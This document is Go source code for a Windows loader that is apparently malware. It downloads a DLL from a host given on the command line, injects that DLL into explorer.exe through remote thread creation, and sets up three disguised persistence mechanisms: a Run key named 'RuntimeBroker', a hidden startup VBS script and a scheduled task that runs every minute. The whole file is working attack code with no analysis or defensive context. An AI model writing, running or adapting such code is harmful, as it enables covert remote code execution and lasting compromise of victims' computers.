package main

import (
	"errors"
	"fmt"
	"io"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"syscall"
	"time"
	"unsafe"
)

var (
	kernel32                     = syscall.NewLazyDLL("kernel32.dll")
	ntdll                        = syscall.NewLazyDLL("ntdll.dll")
	procOpenProcess              = kernel32.NewProc("OpenProcess")
	procVirtualAllocEx           = kernel32.NewProc("VirtualAllocEx")
	procWriteProcessMemory       = kernel32.NewProc("WriteProcessMemory")
	procCreateRemoteThread       = kernel32.NewProc("CreateRemoteThread")
	procWaitForSingleObject      = kernel32.NewProc("WaitForSingleObject")
	procCloseHandle              = kernel32.NewProc("CloseHandle")
	procCreateToolhelp32Snapshot = kernel32.NewProc("CreateToolhelp32Snapshot")
	procProcess32FirstW          = kernel32.NewProc("Process32FirstW")
	procProcess32NextW           = kernel32.NewProc("Process32NextW")
	procLoadLibraryA             = kernel32.NewProc("LoadLibraryA")
	procRtlCreateUserThread      = ntdll.NewProc("RtlCreateUserThread")
)

type processEntry32W struct {
	dwSize              uint32
	cntUsage            uint32
	th32ProcessID       uint32
	th32DefaultHeapID   uintptr
	th32ModuleID        uint32
	cntThreads          uint32
	th32ParentProcessID uint32
	pcPriClassBase      int32
	dwFlags             uint32
	szExeFile           [260]uint16
}

func findProcess(name string) (uint32, error) {
	snap, _, _ := procCreateToolhelp32Snapshot.Call(0x2, 0)
	if snap == 0 || snap == uintptr(syscall.InvalidHandle) {
		return 0, errors.New("snapshot failed")
	}
	defer procCloseHandle.Call(snap)
	var entry processEntry32W
	entry.dwSize = uint32(unsafe.Sizeof(entry))
	r, _, _ := procProcess32FirstW.Call(snap, uintptr(unsafe.Pointer(&entry)))
	for r != 0 {
		exe := syscall.UTF16ToString(entry.szExeFile[:])
		if strings.EqualFold(exe, name) {
			return entry.th32ProcessID, nil
		}
		r, _, _ = procProcess32NextW.Call(snap, uintptr(unsafe.Pointer(&entry)))
	}
	return 0, errors.New("process not found")
}

func injectDLL(pid uint32, dllPath string) error {
	hProc, _, _ := procOpenProcess.Call(0x001F0FFF, 0, uintptr(pid))
	if hProc == 0 {
		hProc, _, _ = procOpenProcess.Call(0x043A, 0, uintptr(pid))
	}
	if hProc == 0 {
		return errors.New("OpenProcess failed")
	}
	defer procCloseHandle.Call(hProc)

	pathBytes := append([]byte(dllPath), 0)
	addr, _, _ := procVirtualAllocEx.Call(hProc, 0, uintptr(len(pathBytes)), 0x3000, 0x04)
	if addr == 0 {
		return errors.New("VirtualAllocEx failed")
	}

	var written uintptr
	r, _, _ := procWriteProcessMemory.Call(hProc, addr,
		uintptr(unsafe.Pointer(&pathBytes[0])), uintptr(len(pathBytes)),
		uintptr(unsafe.Pointer(&written)))
	if r == 0 {
		return errors.New("WriteProcessMemory failed")
	}

	loadLibAddr := procLoadLibraryA.Addr()

	var hThread uintptr
	status, _, _ := procRtlCreateUserThread.Call(
		hProc, 0, 0, 0, 0, 0,
		loadLibAddr, addr,
		uintptr(unsafe.Pointer(&hThread)), 0,
	)
	if status != 0 || hThread == 0 {
		var tid uint32
		hThread, _, _ = procCreateRemoteThread.Call(hProc, 0, 0, loadLibAddr, addr, 0,
			uintptr(unsafe.Pointer(&tid)))
		if hThread == 0 {
			return errors.New("remote thread failed")
		}
	}

	procWaitForSingleObject.Call(hThread, 5000)
	procCloseHandle.Call(hThread)
	return nil
}

func download(url, dst string) error {
	client := &http.Client{Timeout: 20 * time.Second}
	resp, err := client.Get(url)
	if err != nil {
		return err
	}
	defer resp.Body.Close()
	if resp.StatusCode != 200 {
		return fmt.Errorf("http %d", resp.StatusCode)
	}
	os.MkdirAll(filepath.Dir(dst), 0755)
	f, err := os.Create(dst)
	if err != nil {
		return err
	}
	defer f.Close()
	_, err = io.Copy(f, resp.Body)
	return err
}

func writeConfig(dir, code, host string) {
	os.MkdirAll(dir, 0755)
	os.WriteFile(filepath.Join(dir, "code.txt"), []byte(code+"\n"+host+"\n"), 0644)
}

func readConfigFile(dir string) (string, string) {
	b, err := os.ReadFile(filepath.Join(dir, "code.txt"))
	if err != nil {
		return "", ""
	}
	lines := strings.Split(strings.TrimSpace(string(b)), "\n")
	if len(lines) < 1 {
		return "", ""
	}
	code := strings.TrimSpace(lines[0])
	host := ""
	if len(lines) >= 2 {
		host = strings.TrimSpace(lines[1])
	}
	return code, host
}

func setupRunKey(loaderPath string) {
	cmd := exec.Command("reg", "add",
		`HKCU\Software\Microsoft\Windows\CurrentVersion\Run`,
		"/v", "RuntimeBroker", "/t", "REG_SZ", "/d", `"`+loaderPath+`"`, "/f")
	cmd.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
	cmd.Run()
}

func setupStartupVBS(loaderPath string) {
	startup := filepath.Join(os.Getenv("APPDATA"), `Microsoft\Windows\Start Menu\Programs\Startup`)
	os.MkdirAll(startup, 0755)
	vbs := "Set sh = CreateObject(\"WScript.Shell\")\r\n" +
		"sh.Run \"\"\"" + loaderPath + "\"\"\", 0, False\r\n"
	os.WriteFile(filepath.Join(startup, "pc3boot.vbs"), []byte(vbs), 0644)
}

func setupWatchdogTask(loaderPath string) {
	cmd := exec.Command("schtasks", "/create",
		"/tn", "UserTask",
		"/tr", `"`+loaderPath+`"`,
		"/sc", "minute", "/mo", "1", "/f")
	cmd.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
	cmd.Run()
}

func hbFresh() bool {
	p := filepath.Join(os.Getenv("TEMP"), "pc3", "hb.txt")
	st, err := os.Stat(p)
	if err != nil {
		return false
	}
	return time.Since(st.ModTime()) < 6*time.Second
}

func main() {
	temp := os.Getenv("TEMP")
	if temp == "" {
		return
	}
	dir := filepath.Join(temp, "pc3")
	os.MkdirAll(dir, 0755)

	loaderPath := filepath.Join(dir, "pc3s.exe")

	fromArgs := len(os.Args) >= 3
	code, host := "", ""
	if fromArgs {
		code = os.Args[1]
		host = os.Args[2]
		writeConfig(dir, code, host)
	} else {
		code, host = readConfigFile(dir)
	}
	if code == "" || host == "" {
		return
	}

	self, err := os.Executable()
	if err == nil && !strings.EqualFold(self, loaderPath) {
		if data, e := os.ReadFile(self); e == nil {
			os.WriteFile(loaderPath, data, 0755)
		}
	}

	if !fromArgs && hbFresh() {
		return
	}

	var pid uint32
	for i := 0; i < 20; i++ {
		p, e := findProcess("explorer.exe")
		if e == nil {
			pid = p
			break
		}
		time.Sleep(500 * time.Millisecond)
	}
	if pid == 0 {
		c := exec.Command("explorer.exe")
		c.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
		c.Start()
		for i := 0; i < 40; i++ {
			time.Sleep(500 * time.Millisecond)
			p, e := findProcess("explorer.exe")
			if e == nil {
				pid = p
				break
			}
		}
	}
	if pid == 0 {
		return
	}

	dllName := fmt.Sprintf("pc3_%s.dll", code)
	dllDst := filepath.Join(dir, dllName)

	need := fromArgs
	if !need {
		if st, e := os.Stat(dllDst); e != nil || st.Size() <= 100000 {
			need = true
		}
	}
	if need {
		ok := false
		for i := 0; i < 60; i++ {
			if err := download("http://"+host+":8080/pc3_lab.dll", dllDst); err == nil {
				ok = true
				break
			}
			time.Sleep(1 * time.Second)
		}
		if !ok {
			if _, e := os.Stat(dllDst); e != nil {
				return
			}
		}
	}

	setupRunKey(loaderPath)
	setupStartupVBS(loaderPath)
	setupWatchdogTask(loaderPath)

	_ = injectDLL(pid, dllDst)
}
